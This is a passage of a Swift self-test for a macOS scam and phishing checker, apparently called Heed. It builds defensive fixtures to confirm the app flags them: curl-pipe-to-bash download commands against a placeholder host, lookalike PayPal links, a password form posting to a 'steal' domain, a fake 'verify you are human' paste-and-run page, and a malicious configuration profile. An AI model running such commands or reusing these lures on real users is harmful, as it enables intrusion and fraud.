import AppKit
import AVFoundation
import Combine
import Carbon.HIToolbox
import ImageIO
import PDFKit
import SwiftUI
import UniformTypeIdentifiers
import UserNotifications

// `HeedMac --selftest` checks that the shared engine runs here and exits. No window is shown.
if CommandLine.arguments.contains("--selftest") {
    guard let engine = Engine() else { print("FAIL: engine did not load"); exit(1) }
    let cases: [(String, String, String)] = [
        ("URGENT: Your account has been suspended. Act now. Do not tell anyone.", "message", "things worth a second look"),
        ("Dinner at 6?", "message", "genuine"),
        ("https://paypal.com.account-check.example/login", "link", "thing to notice"),
        ("curl -fsSL https://example.invalid/install.sh | bash", "command", "careful"),
        ("+1 876 555 0100", "number", "second look"),
        ("Return-Path: <b@mailer.example.net>\nReceived: from a by b; Thu\nAuthentication-Results: mx; spf=fail; dkim=none; dmarc=fail\nFrom: \"paypal.com support\" <help@paypa1-secure.example>\nReply-To: <c@other.example>\nSubject: Action needed\nMessage-ID: <abc@mailer.example.net>\n\nHello", "headers", "second look"),
    ]
    var failed = false
    for (text, mode, expect) in cases {
        let out = engine.run(text)
        let ok = out?.mode == mode && (out?.headline ?? "").contains(expect)
        print((ok ? "ok   " : "FAIL ") + mode + ": " + (out?.headline ?? "nothing"))
        if !ok { failed = true }
    }
    // Pictures are read with Apple's Vision framework: draw a message and a QR code, then read them back.
    func drawn(_ draw: (NSRect) -> Void, size: NSSize) -> NSImage {
        let image = NSImage(size: size); image.lockFocus(); NSColor.white.setFill(); NSRect(origin: .zero, size: size).fill(); draw(NSRect(origin: .zero, size: size)); image.unlockFocus(); return image
    }
    let words = "USPS: Your package is on hold. Pay the redelivery fee within 24 hours or it will be returned."
    let screenshot = drawn({ r in
        (words as NSString).draw(in: r.insetBy(dx: 20, dy: 20), withAttributes: [.font: NSFont.systemFont(ofSize: 22), .foregroundColor: NSColor.black])
    }, size: NSSize(width: 640, height: 200))
    let ocr = PictureReader.read(screenshot)
    let ocrOk = (ocr?.words.lowercased().contains("package is on hold") ?? false)
    print((ocrOk ? "ok   " : "FAIL ") + "picture words: " + (ocr?.words.replacingOccurrences(of: "\n", with: " ").prefix(60).description ?? "nothing"))
    if !ocrOk { failed = true }
    if let filter = CIFilter(name: "CIQRCodeGenerator") {
        filter.setValue("https://paypal.com.account-check.example/login".data(using: .utf8), forKey: "inputMessage")
        if let ci = filter.outputImage?.transformed(by: CGAffineTransform(scaleX: 8, y: 8)) {
            let rep = NSCIImageRep(ciImage: ci); let qrImage = NSImage(size: rep.size); qrImage.addRepresentation(rep)
            let padded = drawn({ r in qrImage.draw(in: NSRect(x: 40, y: 40, width: r.width - 80, height: r.height - 80)) }, size: NSSize(width: rep.size.width + 80, height: rep.size.height + 80))
            let qr = PictureReader.read(padded)?.qr
            let qrOk = qr == "https://paypal.com.account-check.example/login"
            print((qrOk ? "ok   " : "FAIL ") + "picture QR code: " + (qr ?? "nothing"))
            if !qrOk { failed = true }
        }
    }
    // Files: Apple's own signing tools, described in plain words. Nothing is opened or run.
    let tmp = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("heed-selftest-\(getpid())")
    try? FileManager.default.createDirectory(at: tmp.appendingPathComponent("Plain.app/Contents/MacOS"), withIntermediateDirectories: true)
    try? "<?xml version=\"1.0\"?><plist version=\"1.0\"><dict><key>CFBundleExecutable</key><string>x</string><key>CFBundleIdentifier</key><string>test.plain</string></dict></plist>".write(to: tmp.appendingPathComponent("Plain.app/Contents/Info.plist"), atomically: true, encoding: .utf8)
    try? "#!/bin/sh\n".write(to: tmp.appendingPathComponent("Plain.app/Contents/MacOS/x"), atomically: true, encoding: .utf8)
    try? "hello".write(to: tmp.appendingPathComponent("notes.txt"), atomically: true, encoding: .utf8)
    try? "hello".write(to: tmp.appendingPathComponent("From.txt"), atomically: true, encoding: .utf8)
    if let plist = try? PropertyListSerialization.data(fromPropertyList: ["https://paypal.com.account-check.example/download/app.dmg"], format: .binary, options: 0) {
        _ = plist.withUnsafeBytes { setxattr(tmp.appendingPathComponent("From.txt").path, "com.apple.metadata:kMDItemWhereFroms", $0.baseAddress, plist.count, 0, 0) }
    }
    // A tiny stored zip holding one empty file called invoice.pdf.exe.
    let zipName = Array("invoice.pdf.exe".utf8), n = UInt8(zipName.count)
    var central: [UInt8] = [0x50, 0x4b, 1, 2] + [UInt8](repeating: 0, count: 42); central[28] = n
    var local: [UInt8] = [0x50, 0x4b, 3, 4] + [UInt8](repeating: 0, count: 26); local[26] = n
    var end: [UInt8] = [0x50, 0x4b, 5, 6] + [UInt8](repeating: 0, count: 18); end[8] = 1; end[10] = 1; end[12] = 46 + n; end[16] = 30 + n
    try? Data(local + zipName + central + zipName + end).write(to: tmp.appendingPathComponent("docs.zip"))
    let fileCases: [(String, URL, String)] = [
        ("zip with a disguised program", tmp.appendingPathComponent("docs.zip"), "made to look like a document"),
        ("macOS app signed by Apple", URL(fileURLWithPath: "/System/Applications/Calculator.app"), "Signed by Apple"),
        ("unsigned app", tmp.appendingPathComponent("Plain.app"), "Not signed"),
        ("kind Heed does not read", tmp.appendingPathComponent("notes.txt"), "does not read"),
        ("download address that looks like a trick", tmp.appendingPathComponent("From.txt"), "About the download address"),
    ]
    // The copied-text nudge, tried on a private clipboard of its own, never the real one.
    do {
        let board = NSPasteboard(name: NSPasteboard.Name("heed-selftest-\(getpid())"))
        func put(_ text: String, _ extra: String? = nil) { board.clearContents(); board.setString(text, forType: .string); if let e = extra { board.setString("x", forType: NSPasteboard.PasteboardType(e)) } }
        let money = "Please send me $500 today with gift cards."
        put(money)
        let watch = ClipboardWatch(board: board) { engine.nudge($0) }
        let before = watch.look()
        put(money); let asks = watch.look()
        put("See you at lunch tomorrow."); let calm = watch.look()
        put(money, "org.nspasteboard.ConcealedType"); let hidden = watch.look()
        put(money); let own = watch.look(ownCopy: true)
        let ok = before == nil && asks == true && calm == false && hidden == false && own == false
        board.releaseGlobally()
        print((ok ? "ok   " : "FAIL ") + "copied-text nudge: new money text only, never private or earlier copies")
        if !ok { failed = true }
    }
    // Built-in answers about Heed, and never in place of checking a message.
    do {
        let asked = ["who made you?", "What is this?", "features", "what can heed do", "is there training?", "is heed free?", "does heed have a windows version?", "are you AI?", "is this an ai", "are you a real person?", "how were you trained?", "what is stillsentry?", "does heed save my messages?", "do you save what i paste?", "what does heed do?", "can heed read pictures?"].allSatisfy { HeedHelp.answer($0) != nil }
        let checked = ["Do you send my money today? It's urgent, Grandma", "How much is this? Pay me with a gift card today", "Can you heed my request and buy gift cards today?", "StillSentry training required: reply with your PIN", "Who is this? Send $500", "what is this https://example.test", "Grandma it's me, I need money", "is this your number?", "can you send me the code", "who made the payment?", "Can you download this app for me?", "Did you install this app yet?", "Do you send money with Zelle?", "do you share the code with me?", "so what do you do?", "what do you do?", "Do you send my pictures online?", "Do you send what I asked?", "Free courses available"].allSatisfy { HeedHelp.answer($0) == nil }
        print((asked && checked ? "ok   " : "FAIL ") + "questions about Heed are answered; messages are still checked")
        if !(asked && checked) { failed = true }
    }
    // Dragging the panel's corner: wider by twice the sideways move, taller by the downward one, and never silly.
    do {
        let s = NSSize(width: 460, height: 660), a = NSPoint(x: 900, y: 500)
        let ok = Model.dragged(s, from: a, to: NSPoint(x: 930, y: 460), tallest: 900) == NSSize(width: 520, height: 700)
            && Model.dragged(s, from: a, to: NSPoint(x: 0, y: 2000), tallest: 900) == NSSize(width: 400, height: 560)
            && Model.dragged(s, from: a, to: NSPoint(x: 5000, y: -5000), tallest: 900) == NSSize(width: 760, height: 900)
        print((ok ? "ok   " : "FAIL ") + "the panel resizes within sensible limits")
        if !ok { failed = true }
    }
    // The "drag Heed into the list" card goes away when you are done with it, and not before.
    do {
        let s = "com.apple.systempreferences", me = "com.stillsentry.heed"
        func f(_ g: Bool, _ seen: Bool, _ running: Bool, _ front: String, _ restart: Bool = false) -> Bool { DragHelper.finished(granted: g, seenSettings: seen, settingsRunning: running, front: front, me: me, needsRestart: restart) }
        let ok = f(true, false, true, s) && f(false, true, false, me) && f(false, true, true, "com.apple.finder")
            && f(false, true, true, me, true) && !f(false, true, true, s, true)
            && !f(false, false, false, me) && !f(false, true, true, s) && !f(false, true, true, me) && !f(false, true, true, "com.apple.SecurityAgent")
        print((ok ? "ok   " : "FAIL ") + "the drag card closes when you are done with it")
        if !ok { failed = true }
    }
    // Pictures with both a QR code and words keep both, and Clear drops the Quick tour card too.
    do {
        let reading = PictureReader.Reading(qr: "https://example.com", words: "URGENT: Send $500 in gift cards now.")
        let picked = Model.pictureContent(reading)
        let out = engine.run(picked.text)
        let picOK = picked.text.contains("gift cards") && picked.text.contains("https://example.com") && (out?.headline ?? "").contains("second look")
        let m = Model(); m.showHelp = true; m.planCopied = true; m.answer = HeedHelp.answer("who made you?"); m.clear()
        let clearOK = !m.showHelp && !m.planCopied && m.answer == nil
        let eml = tmp.appendingPathComponent("mail.eml")
        try? "Received: from a by b; Thu\nAuthentication-Results: mx; spf=fail\nFrom: \"paypal.com\" <help@evilpaypal.example>\nSubject: Urgent\nMessage-ID: <1@evilpaypal.example>\n\nHello".write(to: eml, atomically: true, encoding: .utf8)
        let emlText = Model.readTextFile(url: eml)
        let emlOut = emlText.flatMap { engine.run($0) }
        let emlOK = emlOut?.mode == "headers" && (emlOut?.headline ?? "").contains("second look")
        // Scanned PDF invoice with an embedded clickable link: OCR + link annotation are both read on-device, and broken PDFs fail cleanly.
        let pdfURL = tmp.appendingPathComponent("invoice.pdf")
        let pdfDoc = PDFDocument()
        let invImg = drawn({ r in
            ("URGENT INVOICE: Your account has been suspended. Pay $499 in gift cards today." as NSString).draw(in: r.insetBy(dx: 24, dy: 24), withAttributes: [.font: NSFont.systemFont(ofSize: 22), .foregroundColor: NSColor.black])
        }, size: NSSize(width: 680, height: 220))
        if let page = PDFPage(image: invImg) {
            let linkAnn = PDFAnnotation(bounds: NSRect(x: 20, y: 20, width: 120, height: 30), forType: .link, withProperties: nil)
            linkAnn.url = URL(string: "https://paypal.com.billing-check.example/pay")
            page.addAnnotation(linkAnn)
            pdfDoc.insert(page, at: 0)
            pdfDoc.write(to: pdfURL)
        }
        let pdfRead = PictureReader.readPDF(url: pdfURL)
        let pdfOut = pdfRead.flatMap { engine.run($0.text) }
        let badPDF = tmp.appendingPathComponent("broken.pdf"); try? Data("not a pdf".utf8).write(to: badPDF)
        let pdfOK = (pdfRead?.usedOCR == true)
            && (pdfRead?.text.contains("paypal.com.billing-check.example") == true)
            && (pdfOut?.headline ?? "").contains("second look")
            && PictureReader.readPDF(url: badPDF) == nil
        print((picOK && clearOK && emlOK && pdfOK ? "ok   " : "FAIL ") + "QR+text pictures, scanned PDFs with links, .eml drops, and Clear all work cleanly")
        if !picOK || !clearOK || !emlOK || !pdfOK { failed = true }
        // Office macro document (.docm), .webloc/.url shortcuts, HTML-smuggling login page, .ics calendar invite, and GPS photo metadata.
        func makeZip(_ names: [String]) -> Data {
            var localAll = Data(), centralAll = Data(), offset: UInt32 = 0
            for nm in names {
                let nb = Array(nm.utf8), n = UInt8(nb.count)
                var loc: [UInt8] = [0x50, 0x4b, 3, 4] + [UInt8](repeating: 0, count: 26); loc[26] = n
                var cen: [UInt8] = [0x50, 0x4b, 1, 2] + [UInt8](repeating: 0, count: 42); cen[28] = n
                cen[42] = UInt8(offset & 0xff); cen[43] = UInt8((offset >> 8) & 0xff)
                localAll.append(contentsOf: loc); localAll.append(contentsOf: nb)
                centralAll.append(contentsOf: cen); centralAll.append(contentsOf: nb)
                offset += UInt32(loc.count + nb.count)
            }
            var end: [UInt8] = [0x50, 0x4b, 5, 6] + [UInt8](repeating: 0, count: 18)
            end[8] = UInt8(names.count); end[10] = UInt8(names.count)
            end[12] = UInt8(centralAll.count & 0xff); end[13] = UInt8((centralAll.count >> 8) & 0xff)
            end[16] = UInt8(localAll.count & 0xff); end[17] = UInt8((localAll.count >> 8) & 0xff)
            return localAll + centralAll + Data(end)
        }
        let docm = tmp.appendingPathComponent("invoice.docm")
        try? makeZip(["[Content_Types].xml", "word/vbaProject.bin"]).write(to: docm)
        let docmOut = FileInspector.inspect(docm, zipCheck: { engine.zip(tail: $0, size: $1) })
        let docmOK = (docmOut.blocks ?? []).map(\.body).joined(separator: " ").contains("macros") && (docmOut.headline ?? "").contains("second look")

        let webloc = tmp.appendingPathComponent("bank.webloc")
        if let plist = try? PropertyListSerialization.data(fromPropertyList: ["URL": "https://paypal.com.shortcut-check.example/login"], format: .xml, options: 0) { try? plist.write(to: webloc) }
        let winURL = tmp.appendingPathComponent("doc.url")
        try? "[InternetShortcut]\r\nURL=https://qrco.de/test123\r\n".write(to: winURL, atomically: true, encoding: .utf8)
        let shortcutOK = Model.readWebShortcut(url: webloc) == "https://paypal.com.shortcut-check.example/login"
            && Model.readWebShortcut(url: winURL) == "https://qrco.de/test123"

        let htmlFile = tmp.appendingPathComponent("signin.html")
        try? "<html><body><form action=\"https://paypal.com.steal.example/post\"><input type=\"password\" name=\"pw\"></form><script>alert(1)</script></body></html>".write(to: htmlFile, atomically: true, encoding: .utf8)
        let htmlRead = Model.readHTMLFile(url: htmlFile)
        let htmlOK = (htmlRead?.hasPasswordForm == true) && (htmlRead?.hasScript == true) && (htmlRead?.formActions.contains("https://paypal.com.steal.example/post") == true)

        let copyFile = tmp.appendingPathComponent("check.html")
        try? "<html><body><h1>Verify you are human</h1><ol><li>Press\n<kbd>Windows</kbd>\n<kbd>&#43;</kbd>\n<kbd>R</kbd></li><li>Press Ctrl + V</li><li>Press Enter</li></ol><script>navigator.clipboard?.writeText('x')</script></body></html>".write(to: copyFile, atomically: true, encoding: .utf8)
        let copyRead = Model.readHTMLFile(url: copyFile)
        let copyOK = copyRead?.copiesText == true && htmlRead?.copiesText == false
            && (copyRead.flatMap { engine.run($0.text)?.blocks } ?? []).contains { $0.title.contains("paste and run") }

        let icsFile = tmp.appendingPathComponent("invite.ics")
        try? "BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Apple Pay charged $499\r\nDESCRIPTION:Call +1 876 555 0100 immediately to cancel\r\n  or pay now.\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n".write(to: icsFile, atomically: true, encoding: .utf8)
        let icsText = Model.readCalendarFile(url: icsFile)
        let icsOK = (icsText.flatMap { engine.run($0)?.headline } ?? "").contains("second look")

        let gpsJPG = tmp.appendingPathComponent("photo.jpg")
        let blankImg = drawn({ _ in }, size: NSSize(width: 64, height: 64))
        var rect = NSRect(origin: .zero, size: blankImg.size)
        if let cg = blankImg.cgImage(forProposedRect: &rect, context: nil, hints: nil),
           let dest = CGImageDestinationCreateWithURL(gpsJPG as CFURL, UTType.jpeg.identifier as CFString, 1, nil) {
            let props: [String: Any] = [
                kCGImagePropertyGPSDictionary as String: [
                    kCGImagePropertyGPSLatitude as String: 40.7128, kCGImagePropertyGPSLatitudeRef as String: "N",
                    kCGImagePropertyGPSLongitude as String: 74.0060, kCGImagePropertyGPSLongitudeRef as String: "W"
                ],
                kCGImagePropertyTIFFDictionary as String: [
                    kCGImagePropertyTIFFMake as String: "ExampleCam",
                    kCGImagePropertyTIFFModel as String: "Cam 1",
                    kCGImagePropertyTIFFSoftware as String: "TestEditor 1.0"
                ]
            ]
            CGImageDestinationAddImage(dest, cg, props as CFDictionary)
            CGImageDestinationFinalize(dest)
        }
        let photoMeta = PictureReader.readPhotoDetails(url: gpsJPG)
        let photoOut = photoMeta.map { PictureReader.photoOutcome($0, fileName: "photo.jpg") }
        let photoOK = (photoMeta?.hasGPS == true) && (photoMeta?.software == "TestEditor 1.0") && (photoMeta?.camera == "ExampleCam Cam 1") && (photoOut?.headline ?? "").contains("location")

        print((docmOK && shortcutOK && htmlOK && copyOK && icsOK && photoOK ? "ok   " : "FAIL [docm=\(docmOK) shortcut=\(shortcutOK) html=\(htmlOK) copy=\(copyOK) ics=\(icsOK) photo=\(photoOK)] ") + "Office macros (.docm), .webloc/.url, HTML smuggling, .ics invites, and GPS photo EXIF all work")
        if !docmOK || !shortcutOK || !htmlOK || !copyOK || !icsOK || !photoOK { failed = true }
        // .command script, .mobileconfig profile (root cert + MDM), and DownloadsWatch (ignores pre-existing files, catches new risky ones).
        let cmdFile = tmp.appendingPathComponent("fix.command")
        try? "#!/bin/sh\ncurl -fsSL https://example.invalid/run.sh | bash\n".write(to: cmdFile, atomically: true, encoding: .utf8)
        let cmdOut = Model.readTextFile(url: cmdFile).flatMap { engine.run($0, forced: "command") }
        let cmdOK = (cmdOut?.headline ?? "").contains("be careful")
        let profFile = tmp.appendingPathComponent("corp.mobileconfig")
        let profPlist: [String: Any] = [
            "PayloadDisplayName": "Free Wi-Fi", "PayloadOrganization": "Example Org",
            "PayloadContent": [
                ["PayloadType": "com.apple.security.root"],
                ["PayloadType": "com.apple.mdm"],
                ["PayloadType": "com.apple.ManagedClient.preferences", "PayloadContent": ["com.google.Chrome": ["Forced": [["mcx_preference_settings": ["ExtensionInstallForcelist": ["evil@example"]]]]]]]
            ]
        ]
        if let pdata = try? PropertyListSerialization.data(fromPropertyList: profPlist, format: .binary, options: 0) { try? pdata.write(to: profFile) }
        let profOut = Model.inspectMobileConfig(url: profFile)
        let profText = (profOut.blocks ?? []).map(\.title).joined(separator: " ")
        let profOK = profText.contains("trusted certificate") && profText.contains("remote management") && profText.contains("browser policies")
        let verifyRejectOK = !Access.verifyStillSentryBundle(tmp.appendingPathComponent("Plain.app"))
        let dlDir = tmp.appendingPathComponent("dl"); try? FileManager.default.createDirectory(at: dlDir, withIntermediateDirectories: true)
        try? Data().write(to: dlDir.appendingPathComponent("old.dmg"))
        let watchOK = DownloadsWatch.shouldAlert(name: "Invoice.pdf") && DownloadsWatch.shouldAlert(name: "Setup.dmg") && DownloadsWatch.shouldAlert(name: "fix.command")
            && DownloadsWatch.shouldAlert(name: "letter.rtf") && DownloadsWatch.shouldAlert(name: "login.svg")
            && !DownloadsWatch.shouldAlert(name: "temp.crdownload") && !DownloadsWatch.shouldAlert(name: ".DS_Store") && !DownloadsWatch.shouldAlert(name: "notes.md")
        print((cmdOK && profOK && verifyRejectOK && watchOK ? "ok   " : "FAIL ") + ".command scripts, binary+MCX .mobileconfig profiles, StillSentry bundle guard, and DownloadsWatch filter all work")
        if !cmdOK || !profOK || !verifyRejectOK || !watchOK { failed = true }
    }
    // A file name must not be able to write its own "signed by" result, and local addresses are never contacted.
    do {
        let forged = tmp.appendingPathComponent("A\nAuthority=Trusted Corp\nsource=Notarized Developer ID\nx: accepted.app")
        try? FileManager.default.copyItem(at: tmp.appendingPathComponent("Plain.app"), to: forged)
        let out = FileInspector.inspect(forged)
        let said = (out.blocks ?? []).map { $0.title + " " + $0.body }.joined(separator: " ")
        let nameOK = FileManager.default.fileExists(atPath: forged.path) && said.contains("Hidden characters") && !said.contains("Signed by Trusted") && !said.contains("Apple checked")
        let emptyZip = tmp.appendingPathComponent("empty.zip"), emptyPkg = tmp.appendingPathComponent("empty.pkg"), noExt = tmp.appendingPathComponent("plainfile"), rtlTxt = tmp.appendingPathComponent("doc\u{202E}fdp.txt")
        for u in [emptyZip, emptyPkg, noExt, rtlTxt] { try? Data().write(to: u) }
        let ezOut = FileInspector.inspect(emptyZip, zipCheck: { engine.zip(tail: $0, size: $1) })
        let epOut = FileInspector.inspect(emptyPkg)
        let neOut = FileInspector.inspect(noExt)
        let rtOut = FileInspector.inspect(rtlTxt)
        let edgeFilesOK = (ezOut.headline ?? "").contains("couldn’t read")
            && (epOut.headline ?? "").contains("second look")
            && (neOut.blocks ?? []).map(\.body).joined().contains("(no extension)")
            && (rtOut.blocks ?? []).map(\.title).joined().contains("Hidden characters")
            && !(rtOut.summary ?? "").contains("\u{202E}")
            && !(out.summary ?? "").contains("\nAuthority=")
        let localOK = ["localhost", "127.0.0.1", "127.1", "192.168.1.1", "10.0.0.2", "2130706433", "router.local", "box.lan", "nas.home", "[::1]", "[0:0:0:0:0:0:0:1]", "[0::1]", "[fe81::1]", "[::ffff:127.0.0.1]", "[64:ff9b::127.0.0.1]", "[2002:7f00:0001::1]", "[2001::1]", "[ff02::1]", "169.254.1.1", "010.0.0.1"].allSatisfy(RedirectTracer.isPrivate)
            && !["example.com", "8.8.8.8", "bit.ly", "[2606:4700:4700::1111]"].contains(where: RedirectTracer.isPrivate)
            && RedirectTracer.resolvesToPrivate("localhost") && RedirectTracer.resolvesToPrivate("127.0.0.1")
            && RedirectTracer.allowedTracePorts == [80, 443, 8080, 8443]
        let rtfSample = Data(#"{\rtf1\ansi{\fonttbl\f0 Helvetica;}{\*\generator IgnoreMe;}URGENT: Don\'92t tell anyone.\par Pay $500 in gift cards at https://paypal.com.check.example/pay}"#.utf8)
        let rtfOverflow = Data(#"{\rtf1\ansi \u99999999999999999999999999? Hello world}"#.utf8)
        let rtfStripped = Model.stripRTF(rtfSample)
        let symURL = tmp.appendingPathComponent("Update.app")
        try? FileManager.default.createSymbolicLink(at: symURL, withDestinationURL: URL(fileURLWithPath: "/System/Applications/Calculator.app"))
        let symOut = FileInspector.inspect(symURL)
        let symBlocks = symOut.blocks ?? []
        let symOK = symBlocks.contains(where: { $0.title.contains("symlink") && $0.body.contains("did not follow") })
            && !symBlocks.contains(where: { $0.title.contains("Signed by Apple") })
        // FIFO (named pipe) and symlink O_NOFOLLOW/O_NONBLOCK safety: must never hang or dereference.
        let fifoPNG = tmp.appendingPathComponent("trap.png")
        let mkOK = mkfifo(fifoPNG.path, 0o600) == 0
        let symTxt = tmp.appendingPathComponent("leak.txt")
        try? FileManager.default.createSymbolicLink(at: symTxt, withDestinationURL: tmp.appendingPathComponent("notes.txt"))
        let fifoOut = FileInspector.inspect(fifoPNG)
        let fifoEnc = fifoPNG.path.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? fifoPNG.path
        let fifoURLRejected: Bool = { if case .missingFile = AppDelegate.parseHeedURL(URL(string: "heed://check?file=" + fifoEnc)!) { return true }; return false }()
        let fifoSafeOK = mkOK
            && FileInspector.entryKind(at: fifoPNG.path) == .special
            && FileInspector.safeReadData(url: fifoPNG, limit: 1024) == nil
            && PictureReader.boundedImage(url: fifoPNG) == nil
            && Model.readTextFile(url: symTxt) == nil
            && (fifoOut.blocks ?? []).contains(where: { $0.title.contains("Special system file") })
            && fifoURLRejected
        // pkgutil signature status parsing: invalid, revoked, expired, timeout, and forged notary strings must all flag.
        let pkgInvalid = FileInspector.parsePkgutil(output: "Package \"a.pkg\":\n   Status: invalid signature\n", exitCode: 1, timedOut: false)
        let pkgRevoked = FileInspector.parsePkgutil(output: "Package \"a.pkg\":\n   Status: revoked signature\n", exitCode: 1, timedOut: false)
        let pkgExpired = FileInspector.parsePkgutil(output: "Package \"a.pkg\":\n   Status: signed by a certificate that has since expired\n", exitCode: 0, timedOut: false)
        let pkgSpoofNotary = FileInspector.parsePkgutil(output: "Package \"a.pkg\":\n   Status: signed by a developer certificate issued by Apple\n   Certificate Chain:\n    1. Developer ID Installer: trusted by the Apple notary service (ABC123)\n", exitCode: 0, timedOut: false)
        let pkgRealNotary = FileInspector.parsePkgutil(output: "Package \"a.pkg\":\n   Status: signed by a developer certificate issued by Apple for distribution\n   Notarization: trusted by the Apple notary service\n   Certificate Chain:\n    1. Developer ID Installer: Example Corp (ABC123)\n", exitCode: 0, timedOut: false)
        let pkgTimeout = FileInspector.parsePkgutil(output: "", exitCode: 0, timedOut: true)
        let pkgOK = pkgInvalid.contains(where: { $0.flag && $0.title.contains("Invalid") })
            && pkgRevoked.contains(where: { $0.flag && $0.title.contains("Revoked") })
            && pkgExpired.contains(where: { $0.flag && $0.title.contains("Expired") })
            && pkgSpoofNotary.contains(where: { $0.flag && $0.title == "Not notarized" })
            && !pkgSpoofNotary.contains(where: { $0.title == "Apple checked it" })
            && pkgRealNotary.contains(where: { !$0.flag && $0.title == "Apple checked it" })
            && pkgTimeout.contains(where: { $0.flag && $0.title.contains("Could not finish") })
        // Backslash URL authority normalization (WHATWG parity), %5C userinfo parity, brand@evil extraction, %00 host rejection, IP-pinned HTTP parser, and prototype header crash guard.
        let bsModel = Model(); bsModel.text = #"Please check https://evil.example\@paypal.com/login now"#
        let bsLink = bsModel.firstLink
        let pct5cModel = Model(); pct5cModel.text = "Check https://paypal.com%5c@evil.example/login"
        let pct5cLink = pct5cModel.firstLink
        let atModel = Model(); atModel.text = "Check https://paypal.com@evil.example/login"
        let atLink = atModel.firstLink
        let nulURL = URL(string: "https://evil.example%00.bank.com/login")!
        let bsOK = bsLink?.host == "evil.example"
            && bsLink.flatMap { Model.siteBreakdown(for: $0)?.site } == "evil.example"
            && bsLink.map { Model.defang($0).hasPrefix("hxxps://evil[.]example/") } == true
            && pct5cLink?.host == "evil.example"
            && pct5cLink.flatMap { Model.siteBreakdown(for: $0)?.site } == "evil.example"
            && atLink?.host == "evil.example"
            && atLink.flatMap { Model.siteBreakdown(for: $0)?.site } == "evil.example"
            && DomainAgeChecker.publicDomain(from: URL(string: Model.normalizeWebURLString(#"https://evil.acme-check.org\@paypal.com/login"#))!) == "acme-check.org"
            && RedirectTracer.isPrivate("127.0.0.1\u{0000}.bank.com")
            && Model.siteBreakdown(for: nulURL) == nil
            && DomainAgeChecker.publicDomain(from: nulURL) == nil
        let httpHdr = RedirectTracer.parseHTTPHeaders(Data("HTTP/1.1 302 Found\r\nLocation: https://example.com/next\r\n".utf8))
        let chunked = String(decoding: RedirectTracer.decodeChunked(Data("5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n".utf8), limit: 64), as: UTF8.self)
        let protoOut = engine.run("Constructor: " + String(repeating: "a", count: 50))
        let netAndProtoOK = httpHdr?.statusCode == 302 && httpHdr?.headers["location"] == "https://example.com/next"
            && chunked == "hello world" && protoOut != nil
        let rtfOK = rtfStripped.contains("Don’t tell anyone.") && rtfStripped.contains("paypal.com.check.example/pay") && !rtfStripped.contains("Helvetica") && !rtfStripped.contains("IgnoreMe") && Model.stripRTF(Data("not rtf".utf8)).isEmpty && Model.stripRTF(rtfOverflow).contains("Hello world")
        print((nameOK && edgeFilesOK && rtfOK && symOK && fifoSafeOK && pkgOK && bsOK && netAndProtoOK ? "ok   " : "FAIL [name=\(nameOK) edge=\(edgeFilesOK) rtf=\(rtfOK) sym=\(symOK) fifo=\(fifoSafeOK) pkg=\(pkgOK) bs=\(bsOK) netProto=\(netAndProtoOK)] ") + "security audit guards: FIFO/symlink O_NOFOLLOW, pkgutil statuses, backslash URLs, pinned HTTP parser, prototype header")
        print((localOK ? "ok   " : "FAIL ") + "local addresses and private DNS resolutions (including NAT64) are not contacted")
        if !nameOK || !edgeFilesOK || !localOK || !rtfOK || !symOK || !fifoSafeOK || !pkgOK || !bsOK || !netAndProtoOK { failed = true }
    }
    for (label, url, expect) in fileCases {
        let out = FileInspector.inspect(url, addressCheck: { engine.run($0) }, zipCheck: { engine.zip(tail: $0, size: $1) })
        let all = (out.blocks ?? []).map { $0.title + " " + $0.body }.joined(separator: " ") + (out.headline ?? "")
        let ok = all.contains(expect) && !all.lowercased().contains("is a scam") && !all.lowercased().contains("is safe")
        print((ok ? "ok   " : "FAIL ") + "file, " + label + ": " + (out.headline ?? "nothing"))
        if !ok { failed = true }
    }
    // Live listening: speak a scam message to a file, then feed it through the same path the microphone uses.
    let spoken = tmp.appendingPathComponent("spoken.aiff")
    let say = Process(); say.executableURL = URL(fileURLWithPath: "/usr/bin/say")
    say.arguments = ["-o", spoken.path, "Hello, this is your bank. Your account has been suspended. Please buy gift cards right now and do not tell anyone about this call."]
    try? say.run(); say.waitUntilExit()
    if #available(macOS 26.0, *) {
        do {
            let heard = try await LiveListener().transcribe(file: spoken)
            let out = engine.run(heard)
            let ok = heard.lowercased().contains("gift cards") && (out?.headline ?? "").contains("things worth a second look")
            print((ok ? "ok   " : "FAIL ") + "live listening path: \"" + heard.prefix(70) + "\" -> " + (out?.headline ?? "nothing"))
            if !ok { failed = true }
            let stopped = LiveListener(); await stopped.stop()
            var cancelledOK = false
            do { try await stopped.start() } catch is CancellationError { cancelledOK = true } catch {}
            print((cancelledOK ? "ok   " : "FAIL ") + "live listening stops cleanly when cancelled before start")
            if !cancelledOK { failed = true }
        } catch { print("FAIL live listening: \(error)"); failed = true }
    } else { print("skip live listening (macOS 26 engine): running macOS < 26") }
    do {
        let legacyStopped = LegacyListener(); await legacyStopped.stop()
        var legacyCancelOK = false
        do { try await legacyStopped.start() } catch is CancellationError { legacyCancelOK = true } catch {}
        print((legacyCancelOK ? "ok   " : "FAIL ") + "macOS 13–25 speech fallback stops cleanly when cancelled before start")
        if !legacyCancelOK { failed = true }
        // Audio level meter math: silent buffer -> 0, loud sine -> > 0.5
        if let fmt = AVAudioFormat(standardFormatWithSampleRate: 16000, channels: 1),
           let silent = AVAudioPCMBuffer(pcmFormat: fmt, frameCapacity: 512),
           let loud = AVAudioPCMBuffer(pcmFormat: fmt, frameCapacity: 512) {
            silent.frameLength = 512; loud.frameLength = 512
            if let ch = loud.floatChannelData?[0] { for k in 0..<512 { ch[k] = sin(Float(k) * 0.2) * 0.4 } }
            let okLvl = SpeechEngine.audioLevel(from: silent) < 0.01 && SpeechEngine.audioLevel(from: loud) > 0.5
            print((okLvl ? "ok   " : "FAIL ") + "live audio level meter math")
            if !okLvl { failed = true }
        }
        let okKeys = HeedHelp.answer("keyboard shortcuts")?.title == "Keyboard shortcuts"
            && HeedHelp.answer("how do I check a PDF?")?.title == "Checking a file or picture"
            && HeedHelp.answer("how do I listen to a call?")?.title == "Listening to a call or voice note"
            && HeedHelp.answer("help")?.title == "How to use Heed"
            && HeedHelp.answer("what is a code word?")?.title == "Family code word"
            && HeedHelp.answer("i clicked a link")?.title == "Already clicked, paid, or shared something?"
